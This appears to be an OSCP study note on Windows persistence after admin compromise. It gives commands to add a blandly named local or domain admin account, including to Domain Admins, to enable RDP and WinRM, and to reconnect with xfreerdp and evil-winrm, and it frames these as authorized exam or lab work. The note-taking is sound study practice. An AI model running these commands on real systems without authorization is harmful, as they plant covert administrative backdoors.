---
tags: [oscp, active-directory, persistence, post-exploitation, re-access]
aliases: [Persistence, Re-Access, Add Admin User, Enable RDP, Enable WinRM, Maintaining Access]
---

# :LiKeyRound: Persistence And Re-Access

Back to [[00 - AD Playbook (Assumed Breach)]]

Once you have **admin or SYSTEM** on a Windows box, set up a reliable way back in so a dropped shell does not cost you the machine. Do this from an elevated shell (evil-winrm, psexec, RDP, or a reverse shell running as admin/SYSTEM).

> [!tip] Often You Do Not Need A New Account
> The cleanest re-access is to **dump the local admin hash and pass-the-hash back in** - no changes to the box. Create an account only when you want RDP/WinRM convenience or PtH is awkward. See [[04 - Lateral Movement]] and [[05 - Domain Dominance]].

## :LiUserPlus: Create An Admin Account

On a **member or standalone** box, make a local user and give it local admin plus RDP rights.

```cmd
:: Create the user
net user backupadm P@ssw0rd123! /add

:: Local admin
net localgroup Administrators backupadm /add

:: Let it RDP in
net localgroup "Remote Desktop Users" backupadm /add
```

On a **Domain Controller** you already own the domain, so make a domain account instead (or just DCSync - [[05 - Domain Dominance]]):

```cmd
:: Domain account + Domain Admins (heavy - use when you truly need it)
net user backupadm P@ssw0rd123! /add /domain

net group "Domain Admins" backupadm /add /domain
```

- Pick a **believable name** and a strong password you will not forget #important
- `net localgroup Administrators` confirms your user landed in the group

## :LiMonitor: Enable RDP

```cmd
:: Turn RDP on (fDenyTSConnections = 0)
reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Open it in the firewall
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
```

```powershell
:: PowerShell equivalent
Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name fDenyTSConnections -Value 0

Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
```

## :LiTerminalSquare: Enable WinRM

```cmd
:: Quick-config WinRM (adds the listener + firewall rule)
winrm quickconfig -quiet
```

```powershell
:: PowerShell equivalent
Enable-PSRemoting -Force
```

Administrators can use WinRM by default. A non-admin user needs to be in **Remote Management Users**:

```cmd
net localgroup "Remote Management Users" backupadm /add
```

## :LiLogIn: Reconnect From Kali

```bash
:: RDP
xfreerdp /u:backupadm /p:'P@ssw0rd123!' /v:$TARGET /cert:ignore /dynamic-resolution

:: WinRM shell
evil-winrm -i $TARGET -u backupadm -p 'P@ssw0rd123!'

:: SMB / exec check
nxc smb $TARGET -u backupadm -p 'P@ssw0rd123!'
```

## :LiTriangleAlert: Exam Notes

- This is **authorized** post-exploitation - fine in PG, the labs, and the exam #important
- **Write down every change** you make (account name, RDP/WinRM toggles) for the report and so you can undo them
- Do not break the box or disable defences you do not need to - minimal, reversible changes only
- Re-access is a convenience, not a point - get your `proof.txt` and screenshots first

## :LiRepeat: Next

- Move on to the next host: [[04 - Lateral Movement]]
- Take the whole domain: [[05 - Domain Dominance]]
